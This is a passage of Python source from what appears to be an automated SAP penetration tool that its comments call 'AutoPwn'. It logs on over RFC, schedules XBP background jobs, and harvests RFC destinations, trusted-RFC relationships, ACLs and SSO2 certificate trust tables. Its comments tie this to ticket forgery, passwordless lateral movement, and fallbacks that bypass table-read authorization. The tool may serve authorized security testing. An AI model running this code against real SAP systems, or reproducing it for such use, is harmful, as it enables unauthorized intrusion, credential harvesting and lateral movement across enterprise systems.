            # Try TCP connect to gateway port (33XX)
            gw_port = 3300 + int(inst)
            try:
                s = _sock.socket(_sock.AF_INET, _sock.SOCK_STREAM)
                s.settimeout(5)
                s.connect((host, gw_port))
                s.close()
                result["ping_ok"] = True
                result["remote_ip"] = host
                result["remote_hostname"] = host
                result["ping_message"] = f"TCP connect to {host}:{gw_port} OK"
                result["error"] = ""
                logger.info(f"Direct connect to {destination_name} "
                            f"({host}:{gw_port}) succeeded")
            except Exception as e:
                result["error"] = f"TCP connect to {host}:{gw_port} failed: {format_rfc_exception(e)}"

            # Try RFC_SYSTEM_INFO via direct connection to get SID
            if result["ping_ok"]:
                try:
                    with RFCConnection(
                        sdk_path=conn._sdk_path,
                        ashost=host, sysnr=inst,
                        client=client or "000",
                        user=user or "SAPINFO",
                        passwd="",
                    ) as direct:
                        info = direct.call("RFC_SYSTEM_INFO")
                        export = info.get("RFCSI_EXPORT", {})
                        result["remote_sid"] = export.get("RFCSYSID", "").strip()
                        result["remote_hostname"] = export.get("RFCHOST", "").strip()
                        result["logon_ok"] = True
                except Exception:
                    pass  # TCP worked but RFC logon failed — still report ping_ok
            break
    return result


def get_remote_sysinfo(node: SAPNode, destination_name: str,
                       creds: Credentials = None) -> dict:
    """Get remote system info via RFC_GET_SYSTEM_INFO with DESTINATION.

    Calls RFC_GET_SYSTEM_INFO on the source system with DESTINATION
    parameter to retrieve the remote system's SID, hostname, etc.
    Output is in RFCSI_EXPORT field RFCSYSID.

    Returns dict with: sid, hostname, ip, error
    """
    result = {"sid": "", "hostname": "", "ip": "", "error": ""}

    try:
        with _get_connection(node, creds) as conn:
            info = conn.call(
                "RFC_GET_SYSTEM_INFO",
                DESTINATION=destination_name,
            )
            export = info.get("RFCSI_EXPORT", {})
            if isinstance(export, dict):
                result["sid"] = (export.get("RFCSYSID", "") or "").strip()
                result["hostname"] = (export.get("RFCHOST", "") or "").strip()
    except Exception as e:
        result["error"] = format_rfc_exception(e)

    return result


# ---------------------------------------------------------------------------
# Retrieve RFC connections (via RSRFCCHK)
# ---------------------------------------------------------------------------

def retrieve_rfc_connections(node: SAPNode, creds: Credentials = None) -> list:
    """Retrieve Type-3 RFC connections from a system by executing RSRFCCHK.

    Uses the XBP job scheduling approach from poc_remote_abap_exec.py.
    Returns list of RFCConn objects.

    Skips the XBP + RSRFCCHK path when a prior invocation flagged the
    node with ``_rsrfcchk_useless`` — either the job never finished
    within the poll window, or it finished with no rows.  In an
    AutoPwn multi-wave run, the same node otherwise re-runs the
    same 2-minute poll every wave for zero yield.  Operator-reported:
    SB6/AED wasted 6+ min across three waves before this cache.

    Java-only stacks have no RFCDES table and no XBP RSRFCCHK support,
    but they still accept RFC connect attempts on their gateway (33XX)
    just long enough to hit the SAP NW RFC SDK timeout — ~60s per call.
    In AutoPwn's per-wave auto-propagate loop the same 5 Java nodes
    burned ~5 min per wave before this gate.  Return empty immediately
    when ``system_type`` reports pure JAVA with no ABAP kernel.
    """
    connections = []

    _stype = (node.system_type or "").upper()
    if ("JAVA" in _stype
            and "ABAP" not in _stype
            and "HANA" not in _stype):
        print(f"[*] {node.sid}: RFC destination retrieval skipped — "
              f"Java-only stack has no RFCDES/RSRFCCHK "
              f"(system_type={node.system_type!r})")
        return []

    if getattr(node, "_rsrfcchk_useless", False):
        print(f"[*] {node.sid}: RSRFCCHK previously produced no rows — "
              f"skipping XBP job, going straight to RFCDES fallback")
        try:
            with _get_connection(node, creds) as conn:
                return _try_rfc_read_table_fallback(conn, node)
        except Exception as e:
            logger.debug(f"RFCDES fallback (rsrfcchk-cached-useless) "
                          f"failed for {node.sid}: {format_rfc_exception(e)}")
            return []

    try:
        with _get_connection(node, creds) as conn:
            # Step 1: XMI Logon
            print(f"[*] Logging on to XBP interface on {node.sid}...")
            xmi_result = conn.call(
                "BAPI_XMI_LOGON",
                EXTCOMPANY="SAPMAP",
                EXTPRODUCT="SAPMAP",
                INTERFACE="XBP",
                VERSION="3.0",
            )
            ret = xmi_result.get("RETURN", {})
            if isinstance(ret, dict) and ret.get("TYPE", "") in ("E", "A"):
                print(f"[-] {node.sid}: XBP logon failed: {ret.get('MESSAGE', '')}")
                try:
                    node._rsrfcchk_useless = True
                except Exception:
                    pass
                return _try_rfc_read_table_fallback(conn, node)

            # Step 2: Open job
            print(f"[*] Scheduling RSRFCCHK job on {node.sid}...")
            job_result = conn.call(
                "BAPI_XBP_JOB_OPEN",
                JOBNAME=RSRFCCHK_JOB_NAME,
                EXTERNAL_USER_NAME=RSRFCCHK_EXTERNAL_USER,
            )
            jobcount = job_result.get("JOBCOUNT", "")
            if not jobcount:
                print(f"[-] {node.sid}: Failed to open job: {job_result}")
                return _try_rfc_read_table_fallback(conn, node)

            # Step 3: Add ABAP step
            conn.call(
                "BAPI_XBP_JOB_ADD_ABAP_STEP",
                JOBNAME=RSRFCCHK_JOB_NAME,
                JOBCOUNT=jobcount,
                EXTERNAL_USER_NAME=RSRFCCHK_EXTERNAL_USER,
                ABAP_PROGRAM_NAME=RSRFCCHK_PROGRAM,
            )

            # Step 4: Close job
            conn.call(
                "BAPI_XBP_JOB_CLOSE",
                JOBNAME=RSRFCCHK_JOB_NAME,
                JOBCOUNT=jobcount,
                EXTERNAL_USER_NAME=RSRFCCHK_EXTERNAL_USER,
            )

            # Step 5: Start job
            conn.call(
                "BAPI_XBP_JOB_START_IMMEDIATELY",
                JOBNAME=RSRFCCHK_JOB_NAME,
                JOBCOUNT=jobcount,
                EXTERNAL_USER_NAME=RSRFCCHK_EXTERNAL_USER,
            )
            print(f"[*] {node.sid}: Job started, polling for completion...")

            # Step 6: Wait for completion
            finished = False
            for attempt in range(DEFAULT_MAX_POLL_ATTEMPTS):
                status_result = conn.call(
                    "BAPI_XBP_JOB_STATUS_GET",
                    JOBNAME=RSRFCCHK_JOB_NAME,
                    JOBCOUNT=jobcount,
                    EXTERNAL_USER_NAME=RSRFCCHK_EXTERNAL_USER,
                )
                status = status_result.get("STATUS", "?")
                if status == "F":
                    finished = True
                    break
                if status == "X":
                    print(f"[-] {node.sid}: Job aborted")
                    break
                time.sleep(DEFAULT_POLL_INTERVAL)

            if not finished:
                print(f"[-] {node.sid}: Job did not finish, trying table fallback...")
                try:
                    node._rsrfcchk_useless = True
                except Exception:
                    pass
                return _try_rfc_read_table_fallback(conn, node)

            # Step 7: Read spool output
            print(f"[+] {node.sid}: Job finished, reading spool output...")
            try:
                spool_result = conn.call(
                    "BAPI_XBP_JOB_SPOOLLIST_READ",
                    JOBNAME=RSRFCCHK_JOB_NAME,
                    JOBCOUNT=jobcount,
                    STEP_NUMBER=1,
                    EXTERNAL_USER_NAME=RSRFCCHK_EXTERNAL_USER,
                )
                spool_lines = spool_result.get("SPOOL_LIST", [])
                if spool_lines:
                    connections = _parse_rsrfcchk_output(spool_lines, node)
                    # Validate: if destination names look like instance numbers
                    # (pure digits ≤2 chars), the spool format wasn't parsed correctly
                    if connections and all(
                        c.destination_name.isdigit() and len(c.destination_name) <= 2
                        for c in connections
                    ):
                        print(f"[*] {node.sid}: Spool format mismatch (kernel {node.kernel or '?'}), "
                              f"using RFCDES table instead...")
                        connections = _try_rfc_read_table_fallback(conn, node)
                    else:
                        print(f"[+] {node.sid}: Parsed {len(connections)} RFC connections from spool")
                else:
                    print(f"[*] {node.sid}: No spool output, trying table fallback...")
                    connections = _try_rfc_read_table_fallback(conn, node)
            except Exception as e:
                logger.debug(f"Spool read error: {format_rfc_exception(e)}")
                connections = _try_rfc_read_table_fallback(conn, node)

            # XMI Logoff
            try:
                conn.call("BAPI_XMI_LOGOFF", INTERFACE="XBP")
            except Exception:
                pass

            # If RSRFCCHK yielded nothing, fall back to RFCDES table
            if not connections:
                print(f"[*] {node.sid}: No connections from RSRFCCHK, trying RFCDES fallback...")
                try:
                    node._rsrfcchk_useless = True
                except Exception:
                    pass
                connections = _try_rfc_read_table_fallback(conn, node)

    except Exception as e:
        logger.error(f"RFC connection retrieval failed for {node.sid}: {format_rfc_exception(e)}")
        print(f"[-] {node.sid}: Failed to retrieve RFC connections: {format_rfc_exception(e)}")
        # Last resort: try RFCDES in a fresh connection
        try:
            with _get_connection(node, creds) as conn:
                connections = _try_rfc_read_table_fallback(conn, node)
        except Exception as e2:
            logger.debug(f"RFCDES fallback also failed: {format_rfc_exception(e2)}")

    # 3rd fallback: bypass RFC_GET_FUNCTION_INTERFACE using call_raw
    if not connections:
        try:
            with _get_connection(node, creds) as conn:
                connections = _try_rfcdes_raw_fallback(conn, node)
        except Exception as e3:
            logger.debug(f"call_raw RFCDES fallback also failed: {format_rfc_exception(e3)}")

    # 4th fallback: GET_TABLEBLOCK_COMPRESSED_RFC (bypasses both
    # RFC_GET_FUNCTION_INTERFACE and RFC_READ_TABLE authorization)
    if not connections:
        try:
            with _get_connection(node, creds) as conn:
                connections = _try_tableblock_compressed_fallback(conn, node)
        except Exception as e4:
            logger.debug(f"GET_TABLEBLOCK_COMPRESSED_RFC fallback failed: {format_rfc_exception(e4)}")

    # Supplement: RSRFCCHK only reports destinations with stored
    # passwords.  Trusted RFC destinations (no stored password, Type-3)
    # are invisible to it.  Always read RFCDES separately for those.
    connections = _supplement_trusted_destinations(
        connections, node, creds)

    return connections


# ---------------------------------------------------------------------------
# Supplement: discover trusted RFC destinations missed by RSRFCCHK
# ---------------------------------------------------------------------------

def _supplement_trusted_destinations(
        existing: list, node: SAPNode, creds: Credentials = None) -> list:
    """Read RFCDES for Type-3 destinations WITHOUT stored passwords.

    RSRFCCHK (the primary retrieval path) only reports destinations
    with stored credentials.  Trusted RFC destinations use assertion
    tickets and have no stored password, so RSRFCCHK misses them.
    This function reads RFCDES specifically for those and merges them
    into the existing list.
    """
    known_dests = {c.destination_name for c in existing}
    trusted_conns = []

    try:
        with _get_connection(node, creds) as conn:
            result = conn.call(
                RFC_READ_TABLE,
                QUERY_TABLE="RFCDES",
                DELIMITER="|",
                FIELDS=[
                    {"FIELDNAME": "RFCDEST"},
                    {"FIELDNAME": "RFCTYPE"},
                    {"FIELDNAME": "RFCOPTIONS"},
                ],
                OPTIONS=[{"TEXT": "RFCTYPE = '3'"}],
                ROWCOUNT=500,
            )

            data = result.get("DATA", [])
            for row in data:
                wa = row.get("WA", "")
                parts = wa.split("|")
                if len(parts) < 2:
                    continue
                dest_name = parts[0].strip()
                rfctype = parts[1].strip() if len(parts) > 1 else ""
                options = parts[2].strip() if len(parts) > 2 else ""

                if rfctype != "3":
                    continue
                if "%_PWD" in options:
                    continue
                # Trust marker: Q=Y in RFCOPTIONS (SM59 "Trust
                # Relationship = Yes").  Without it, this is just a
                # local / no-password destination, NOT a trusted RFC.
                if not _rfcdes_is_trusted(rfctype, options):
                    continue
                if dest_name in known_dests:
                    continue

                conn_obj = _build_rfcdes_conn(
                    node, dest_name, rfctype, options)
                conn_obj.trusted_system = True
                conn_obj.trust_type = "trusted_rfc"
                trusted_conns.append(conn_obj)
                known_dests.add(dest_name)

    except Exception as e:
        logger.debug(f"Trusted-destination supplement failed for "
                     f"{node.sid}: {format_rfc_exception(e)}")

    if trusted_conns:
        print(f"[+] {node.sid}: Found {len(trusted_conns)} additional "
              f"trusted RFC destination(s) without stored password")
        existing.extend(trusted_conns)

    return existing


# ---------------------------------------------------------------------------
# Retrieve outbound trust table (RFCTRUST) — caller-side
# ---------------------------------------------------------------------------

def retrieve_rfctrust(node: SAPNode, creds: Credentials = None) -> list:
    """Read RFCTRUST to discover outbound trust relationships from this system.

    RFCTRUST stores which remote systems this node has established
    trusted RFC relationships with.  Each entry means: this system
    (RFCTRUSTSY) can make trusted RFC calls to the target system
    (RFCTRUSTID) using assertion tickets.

    Returns list of dicts with keys: rfctrustid, rfctrustsy,
    tlicense_nr, llicense_nr, rfcmsgsrv.
    """
    entries = []
    fields_to_read = [
        "RFCTRUSTID", "RFCTRUSTSY", "TLICENSE_NR",
        "LLICENSE_NR", "RFCMSGSRV",
    ]

    try:
        with _get_connection(node, creds) as conn:
            result = conn.call(
                RFC_READ_TABLE,
                QUERY_TABLE="RFCTRUST",
                DELIMITER="|",
                FIELDS=[{"FIELDNAME": f} for f in fields_to_read],
                ROWCOUNT=200,
            )
            data = result.get("DATA", [])
            for row in data:
                wa = row.get("WA", "")
                parts = [p.strip() for p in wa.split("|")]
                if len(parts) < 2:
                    continue
                entry = {
                    "rfctrustid":  parts[0] if len(parts) > 0 else "",
                    "rfctrustsy":  parts[1] if len(parts) > 1 else "",
                    "tlicense_nr": parts[2] if len(parts) > 2 else "",
                    "llicense_nr": parts[3] if len(parts) > 3 else "",
                    "rfcmsgsrv":   parts[4] if len(parts) > 4 else "",
                }
                entries.append(entry)

            if entries:
                targets = [e["rfctrustid"] for e in entries
                           if e["rfctrustid"]]
                print(f"[+] {node.sid}: RFCTRUST has {len(entries)} "
                      f"outbound trust entries → "
                      f"{', '.join(targets)}")
            else:
                print(f"[*] {node.sid}: RFCTRUST is empty — no "
                      f"outbound trusted-RFC relationships")

    except Exception as e:
        err = format_rfc_exception(e)
        if "NOT_AUTHORIZED" in err or "TABLE_WITHOUT_DATA" in err:
            logger.debug(f"RFCTRUST read on {node.sid}: {err}")
            print(f"[*] {node.sid}: RFCTRUST not readable "
                  f"(auth or empty)")
        else:
            logger.debug(f"RFCTRUST read failed on {node.sid}: {err}")
            print(f"[-] {node.sid}: Could not read RFCTRUST: "
                  f"{err[:80]}")

    return entries


# ---------------------------------------------------------------------------
# Retrieve inbound trusted-RFC ACL (RFCSYSACL)
# ---------------------------------------------------------------------------

def retrieve_rfcsysacl(node: SAPNode, creds: Credentials = None) -> list:
    """Read RFCSYSACL to discover which remote systems are trusted as
    inbound callers on this system.

    Returns list of dicts with keys: rfcsysid, rfcclient, rfcequser,
    rfcuser, rfcsnc, rfcsameusr.  Each entry means: the remote system
    (rfcsysid/rfcclient) is allowed to make trusted RFC calls into
    this system.  If rfcequser='Y', any user from the remote system
    maps to the same-named user here — the passwordless lateral
    movement case.
    """
    entries = []
    # Kernel-version-specific field set.  RFCSYSACL's columns vary:
    # kernel 720/730 lacks RFCEQUSER/RFCUSER/RFCSAMEUSR, while 754+
    # ships them all.  Ask FIRST for everything; on FIELD_NOT_VALID
    # (operator-reported NW 7.30 stack) probe the schema via
    # DDIF_FIELDINFO_GET and retry with the intersected list.
    fields_to_read = [
        "RFCSYSID", "RFCCLIENT", "RFCEQUSER",
        "RFCUSER", "RFCSNC", "RFCSAMEUSR",
    ]

    def _read_with_fields(fields):
        with _get_connection(node, creds) as conn:
            return conn.call(
                RFC_READ_TABLE,
                QUERY_TABLE="RFCSYSACL",
                DELIMITER="|",
                FIELDS=[{"FIELDNAME": f} for f in fields],
                ROWCOUNT=200,
            )

    def _probe_existing_fields(all_wanted):
        """Return the subset of ``all_wanted`` that exists on this
        kernel.  Uses DDIF_FIELDINFO_GET (metadata-only, cheap).
        Falls back to the input list on any error so the caller
        surfaces the original FIELD_NOT_VALID rather than a
        misleading schema-probe error.
        """
        try:
            cols = get_table_columns(node, "RFCSYSACL", creds=creds)
        except Exception:
            return all_wanted
        if not cols:
            return all_wanted
        available = {c.upper() for c in cols}
        return [f for f in all_wanted if f in available]

    try:
        try:
            result = _read_with_fields(fields_to_read)
        except Exception as e:
            err = format_rfc_exception(e)
            if "FIELD_NOT_VALID" not in err:
                raise
            # Older kernel — reduce the field list to what actually
            # exists on this system and retry.
            existing = _probe_existing_fields(fields_to_read)
            if not existing or existing == fields_to_read:
                # Probe didn't help (no schema access, or all fields
                # exist yet the call still errored).  Re-raise so the
                # outer handler logs the original error.
                raise
            print(f"[*] {node.sid}: RFCSYSACL kernel schema differs "
                  f"({len(fields_to_read) - len(existing)} field(s) "
                  f"missing) — retrying with "
                  f"{'/'.join(existing)}")
            fields_to_read = existing
            result = _read_with_fields(fields_to_read)

        # Build a column-name → row-index map so we can populate the
        # entry dict tolerantly (missing columns land as "").
        col_idx = {name.upper(): i
                   for i, name in enumerate(fields_to_read)}
        data = result.get("DATA", [])
        for row in data:
            wa = row.get("WA", "")
            parts = [p.strip() for p in wa.split("|")]
            def _col(name):
                i = col_idx.get(name)
                return parts[i] if i is not None and i < len(parts) else ""
            entries.append({
                "rfcsysid":  _col("RFCSYSID"),
                "rfcclient": _col("RFCCLIENT"),
                "rfcequser": _col("RFCEQUSER"),
                "rfcuser":   _col("RFCUSER"),
                "rfcsnc":    _col("RFCSNC"),
                "rfcsameusr":_col("RFCSAMEUSR"),
            })

        if entries:
            eq_y = sum(1 for e in entries if e["rfcequser"] == "Y")
            print(f"[+] {node.sid}: RFCSYSACL has {len(entries)} "
                  f"trusted-caller entries ({eq_y} with RFCEQUSER=Y)")
        else:
            print(f"[*] {node.sid}: RFCSYSACL is empty — no inbound "
                  f"trusted-RFC callers configured")

    except Exception as e:
        err = format_rfc_exception(e)
        if "NOT_AUTHORIZED" in err or "TABLE_WITHOUT_DATA" in err:
            logger.debug(f"RFCSYSACL read on {node.sid}: {err}")
            print(f"[*] {node.sid}: RFCSYSACL not readable "
                  f"(auth or empty)")
        else:
            logger.debug(f"RFCSYSACL read failed on {node.sid}: {err}")
            print(f"[-] {node.sid}: Could not read RFCSYSACL: "
                  f"{err[:80]}")

    return entries


# ---------------------------------------------------------------------------
# Retrieve STRUSTSSO2 trust list — which issuer PSEs this system trusts
# ---------------------------------------------------------------------------

def retrieve_strustsso2_trust_via_soap(node: SAPNode,
                                        soap_session) -> list:
    """SOAP-RFC variant of retrieve_strustsso2_trust for HTTP-only
    targets.

    Covers just the system-level trust tables (TWPSSO2ACL, USRSYSACL,
    TWPSSOAPLCT) — the ones that matter for ticket-forgery analysis.
    Skips DDIF_FIELDINFO_GET (no SOAP wrapper) and uses a static
    column list per known kernel.  User-level paths (USREXTID, USRACL)
    and the SSF FM probe are left out: they're intelligence-only and
    not worth a one-shot SOAP envelope for each.  Operator who wants
    them runs against a target with an open gateway.

    Same return shape as retrieve_strustsso2_trust so the GUI's
    trust-graph builder doesn't care which transport ran.
    """
    print(f"[*] {node.sid}: STRUSTSSO2 discovery via SOAP-RFC (system "
          f"trust tables only; user-level paths skipped)")
    entries = []
    seen_keys = set()

    # Static columns per kernel-version — DDIF discovery isn't
    # available over SOAP yet, so we hard-code the most common
    # signature shared by NW 7.40/7.50/7.54 + S/4 2020+.
    _SOAP_TRUST_TABLES = {
        "TWPSSO2ACL":  ["TRUSTSY", "TRUSTCL", "TRUSTSUBJ",
                         "TRUSTISS", "SERNO"],
        "USRSYSACL":   ["TRUSTSY", "TRUSTCL", "TRUSTSUBJ",
                         "TRUSTISS", "SERNO"],
        "TWPSSOAPLCT": ["TRUSTSY", "TRUSTCL", "TRUSTSUBJ",
                         "TRUSTISS", "SERNO"],
    }
    for tbl, fields in _SOAP_TRUST_TABLES.items():
        try:
            r = soap_session.read_table(
                tbl, fields=fields, max_rows=500)
        except Exception as e:
            print(f"[-] {node.sid}: {tbl} SOAP read raised: {e}")
            continue
        if not r.get("ok"):
            err = (r.get("error") or "")[:80]
            print(f"[*] {node.sid}: {tbl} not readable via SOAP "
                  f"({err}) — kernel may use different columns")
            continue
        rows = r.get("rows", [])
        if not rows:
            print(f"[*] {node.sid}: {tbl} is empty (0 rows)")
            continue
        print(f"[+] {node.sid}: {tbl} returned {len(rows)} row(s) "
              f"via SOAP")
        for row in rows:
            sysid   = (row.get("TRUSTSY", "") or "").strip()
            client  = (row.get("TRUSTCL", "") or "").strip()
            subject = (row.get("TRUSTSUBJ", "") or "").strip()
            issuer  = (row.get("TRUSTISS", "") or "").strip()
            serial  = (row.get("SERNO", "") or "").strip()
            if not (sysid or subject):
                continue
            key = ("strust", client, sysid, subject, serial)
            if key in seen_keys:
                continue
            seen_keys.add(key)
            entries.append({
                "issuer_sid": "", "issuer_client": "",
                "subject_dn": subject, "issuer_dn": issuer,
                "serial": serial, "source": tbl,
                "trusting_client": client, "kind": "system",
            })
    print(f"[+] {node.sid}: STRUSTSSO2 SOAP discovery — "
          f"{len(entries)} system-level entries")
    return entries


def retrieve_strustsso2_trust(node: SAPNode,
                              creds: Credentials = None) -> list:
    """Discover STRUSTSSO2 trust entries on this system.

    Two kinds of trust are surfaced — system-level (relevant for
    MYSAPSSO2 ticket forgery) and user-level (intelligence about
    external identity mappings).  The caller decides what to do
    with each by inspecting the ``source`` field.

    Discovery paths (all attempted; missing/empty/locked tables are
    skipped silently):

      1. **TWPSSO2ACL** — the actual STRUSTSSO2 SSO2 ACL table.
         Maps (trusted SYSID, trusted CLIENT) -> trusted cert
         subject.  This is the **system-level** trust table — the
         one that matters for ticket forgery.
      2. **USRSYSACL** — Workplace user→system ACL, populated on
         some kernels as a mirror of TWPSSO2ACL.
      3. **TWPSSOAPLCT** — older portal SSO2 ACL variant.
      4. **USREXTID** — external user identity mappings (X.509 DN,
         LDAP DN, SAML NameID, email) — **user-level**, useful for
         enumeration but NOT for ticket forgery.
      5. **USRACL** — X.509 user cert trust — **user-level**.
      6. ``SSF_C_GET_CERTIFICATE_LIST_OF_PSE`` FM — dumps the named
         PSE's trustbox.  Tries common SAPSYS applic names.

    Returns list of dicts: {issuer_sid, issuer_client, subject_dn,
    issuer_dn, serial, source, trusting_client, kind}.

    ``kind`` is "system" or "user".  Caller should cross-reference
    system-kind subject_dn against known SAPNode.sapsys_cert_subject_dn
    to resolve the issuer SID.
    """
    entries = []
    seen_keys = set()

    def _add(kind, source, **fields):
        subject = (fields.get("subject_dn") or "").strip()
        serial  = (fields.get("serial") or "").strip()
        client  = (fields.get("trusting_client") or "").strip()
        sysid   = (fields.get("issuer_sid") or "").strip()
        key = (source, client, sysid, subject, serial)
        if key in seen_keys:
            return
        seen_keys.add(key)
        entry = {
            "issuer_sid": "",
            "issuer_client": "",
            "subject_dn": "",
            "issuer_dn": "",
            "serial": "",
            "source": source,
            "trusting_client": "",
            "kind": kind,
        }
        entry.update({k: v for k, v in fields.items() if v is not None})
        entries.append(entry)

    # ---- Methods 1+2: System-trust tables with dynamic columns ----
    # Field names vary across NW kernel versions, so we discover
    # the actual column list via DDIF_FIELDINFO_GET and map by
    # substring match (TRUST*SY -> issuer_sid, *SUBJECT -> subject,
    # etc.).
    def _match_field(cols, *patterns):
        """Return first column matching any of the substring patterns."""
        cols_u = [c.upper() for c in cols]
        for pat in patterns:
            p = pat.upper()
            for i, c in enumerate(cols_u):
                if p in c:
                    return cols[i]
        return None

    for tbl in ("TWPSSO2ACL", "USRSYSACL", "TWPSSOAPLCT"):
        try:
            cols = get_table_columns(node, tbl, creds=creds)
        except Exception as e:
            logger.debug(f"{tbl} column discovery on {node.sid}: "
                         f"{format_rfc_exception(e)}")
            cols = []
        if not cols:
            print(f"[*] {node.sid}: table {tbl} not present "
                  f"(or no auth for DDIF_FIELDINFO_GET)")
            continue

        print(f"[*] {node.sid}: {tbl} columns: "
              f"{', '.join(cols[:20])}"
              f"{' …' if len(cols) > 20 else ''}")

        col_sysid   = _match_field(cols, "TRUSTSY", "RFCSYSID",
                                    "SYSID")
        col_client  = _match_field(cols, "TRUSTCL", "RFCCLIENT",
                                    "CLIENT", "MANDT")
        col_subject = _match_field(cols, "SUBJECT", "TRUSTSUBJ",
                                    "TRUSTPSE", "DN")
        col_issuer  = _match_field(cols, "ISSUER", "TRUSTISS")
        col_serial  = _match_field(cols, "SERIAL", "SERNO")

        fields_to_read = [f for f in (col_sysid, col_client,
                                       col_subject, col_issuer,
                                       col_serial) if f]
        if not fields_to_read:
            # No identifying columns matched our patterns; read ALL
            # columns (up to a row-width sane limit) so the user can
            # see what data the table holds.
            print(f"[*] {node.sid}: {tbl}: column patterns didn't "
                  f"match — reading ALL columns to expose raw data")
            fields_to_read = cols[:8]

        print(f"[*] {node.sid}: reading {tbl} with columns "
              f"{', '.join(fields_to_read)}")

        try:
            rows = read_table(node, tbl, fields=fields_to_read,
                              max_rows=500, creds=creds, quiet=True)
        except Exception as e:
            logger.debug(f"{tbl} read on {node.sid}: "
                         f"{format_rfc_exception(e)}")
            print(f"[-] {node.sid}: {tbl} read failed: "
                  f"{format_rfc_exception(e)[:80]}")
            continue

        if not rows:
            print(f"[*] {node.sid}: {tbl} is empty (0 rows)")
            continue

        print(f"[+] {node.sid}: {tbl} returned {len(rows)} row(s)")

        for r in rows:
            sysid   = (r.get(col_sysid)   if col_sysid   else "") or ""
            client  = (r.get(col_client)  if col_client  else "") or ""
            subject = (r.get(col_subject) if col_subject else "") or ""
            issuer  = (r.get(col_issuer)  if col_issuer  else "") or ""
            serial  = (r.get(col_serial)  if col_serial  else "") or ""
            sysid = sysid.strip()
            subject = subject.strip()
            # If neither identifying column matched but we have data,
            # surface the FIRST non-empty column value as subject_dn
            # so the operator can see something rather than silently
            # dropping the row.
            if not sysid and not subject:
                for c in fields_to_read:
                    v = (r.get(c) or "").strip()
                    if v and v not in ("000", "100", "001"):
                        subject = v
                        break
            if not sysid and not subject:
                continue
            _add("system", tbl,
                 issuer_sid=sysid, issuer_client=client.strip(),
                 subject_dn=subject, issuer_dn=issuer.strip(),
                 serial=serial.strip())

    # ---- Method 3: USREXTID — user-level identity mappings --------
    try:
        with _get_connection(node, creds) as conn:
            result = conn.call(
                RFC_READ_TABLE,
                QUERY_TABLE="USREXTID",
                DELIMITER="|",
                FIELDS=[
                    {"FIELDNAME": "MANDT"},
                    {"FIELDNAME": "TYPE"},
                    {"FIELDNAME": "EXTID"},
                    {"FIELDNAME": "BNAME"},
                ],
                ROWCOUNT=500,
            )
            for row in result.get("DATA", []):
                parts = [p.strip() for p in row.get("WA", "").split("|")]
                if len(parts) < 3:
                    continue
                client = parts[0]
                idtype = parts[1]
                extid  = parts[2]
                bname  = parts[3] if len(parts) > 3 else ""
                if not extid:
                    continue
                _add("user", f"USREXTID:{idtype}",
                     subject_dn=extid,
                     trusting_client=client,
                     issuer_dn=bname)
    except Exception as e:
        logger.debug(f"USREXTID read on {node.sid}: "
                     f"{format_rfc_exception(e)}")

    # ---- Method 4: USRACL — X.509 user cert trust -----------------
    try:
        with _get_connection(node, creds) as conn:
            result = conn.call(
                RFC_READ_TABLE,
                QUERY_TABLE="USRACL",
                DELIMITER="|",
                FIELDS=[
                    {"FIELDNAME": "MANDT"},
                    {"FIELDNAME": "BNAME"},
                    {"FIELDNAME": "SUBJECT"},
                    {"FIELDNAME": "ISSUER"},
                    {"FIELDNAME": "SERIALNO"},
                ],
                ROWCOUNT=500,
            )
            for row in result.get("DATA", []):
                parts = [p.strip() for p in row.get("WA", "").split("|")]
                if len(parts) < 4:
                    continue
                client  = parts[0]
                subject = parts[2] if len(parts) > 2 else ""
                issuer  = parts[3] if len(parts) > 3 else ""
                serial  = parts[4] if len(parts) > 4 else ""
                if not subject:
                    continue
                _add("user", "USRACL",
                     subject_dn=subject, issuer_dn=issuer,
                     serial=serial, trusting_client=client)
    except Exception as e:
        logger.debug(f"USRACL read on {node.sid}: "
                     f"{format_rfc_exception(e)}")

    # ---- Method 5: SSF FM trustbox dump ---------------------------
    # The System PSE trustbox is the authoritative source of which
    # signing certs this system accepts for SSO2 tickets.  On modern
    # S/4HANA the System PSE applic is "DFAULT"; older NW kernels
    # used "SYSPSEAPPLSRV".  Try a few; auth-gated on some systems.
    for applic in ("DFAULT", "SYS_PSE_DFAULT", "SYSPSEAPPLSRV",
                   "SAPSYS"):
        try:
            with _get_connection(node, creds) as conn:
                result = conn.call(
                    "SSF_C_GET_CERTIFICATE_LIST_OF_PSE",
                    STR_APPLIC=applic,
                )
                for cert in result.get("CERTIFICATELIST", []) or []:
                    if not isinstance(cert, dict):
                        continue
                    subject = (cert.get("SUBJECT") or "").strip()
                    issuer  = (cert.get("ISSUER") or "").strip()
                    serial  = (cert.get("SERIALNO") or "").strip()
                    if not subject:
                        continue
                    _add("system",
                         f"SSF_C_GET_CERTIFICATE_LIST_OF_PSE/{applic}",
                         subject_dn=subject, issuer_dn=issuer,
                         serial=serial)
        except Exception as e:
            logger.debug(
                f"SSF_C_GET_CERTIFICATE_LIST_OF_PSE({applic}) "
                f"on {node.sid}: {format_rfc_exception(e)}")

    sys_count = sum(1 for e in entries if e["kind"] == "system")
    usr_count = sum(1 for e in entries if e["kind"] == "user")
    if entries:
        sources = sorted({e["source"] for e in entries})
        print(f"[+] {node.sid}: STRUSTSSO2 discovery found "
              f"{sys_count} system-trust + {usr_count} user-identity "
              f"entries (sources: {', '.join(sources)})")
    else:
        print(f"[*] {node.sid}: No STRUSTSSO2 trust entries found "
              f"(no SSO2 trust configured or tables not readable)")

    return entries


def _parse_rsrfcchk_output(spool_lines: list, node: SAPNode) -> list:
    """Parse RSRFCCHK spool output into RFCConn objects."""
    connections = []

    for line in spool_lines:
        text = line.get("LINE", "") or line.get("WA", "") or str(line)
        # RSRFCCHK output format varies but typically contains:
        # Destination name, host, instance, client, user, connection type
        # Parse heuristically
        text = text.strip()
        if not text or text.startswith("*") or text.startswith("-"):
            continue

        # Try to extract type-3 connection info
        # Format typically: DESTNAME | HOST | INST | CLIENT | USER | TYPE
        parts = [p.strip() for p in text.split("|")]
        if len(parts) >= 4:
            dest_name = parts[0] if len(parts) > 0 else ""
            target_host = parts[1] if len(parts) > 1 else ""
            inst_nr = parts[2] if len(parts) > 2 else ""
            rfc_user = parts[3] if len(parts) > 3 else ""
            client = parts[4] if len(parts) > 4 else ""

            if dest_name:
                conn = RFCConn(
                    source_sid=node.sid,
                    source_host=node.hostname or node.ip,
                    target_host=target_host,
                    target_instance_nr=inst_nr,
                    destination_name=dest_name,
                    rfc_user=rfc_user,
                    client=client,
                )
                connections.append(conn)

    return connections


def _try_rfc_read_table_fallback(conn, node: SAPNode) -> list:
    """Fallback: read RFCDES for Type-3 / Type-G / Type-H destinations.

    Captures both password-authenticated and trusted (no stored password)
